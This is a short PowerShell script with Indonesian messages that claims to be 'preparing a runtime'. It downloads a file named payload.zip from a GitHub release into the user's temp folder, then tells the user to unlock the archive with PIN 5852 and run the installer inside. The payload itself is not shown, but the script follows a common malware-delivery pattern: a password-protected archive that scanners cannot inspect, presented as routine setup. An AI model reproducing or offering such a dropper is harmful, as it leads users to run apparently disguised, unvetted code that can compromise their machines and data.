$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-fy.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/net2030/peroxy-fy/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
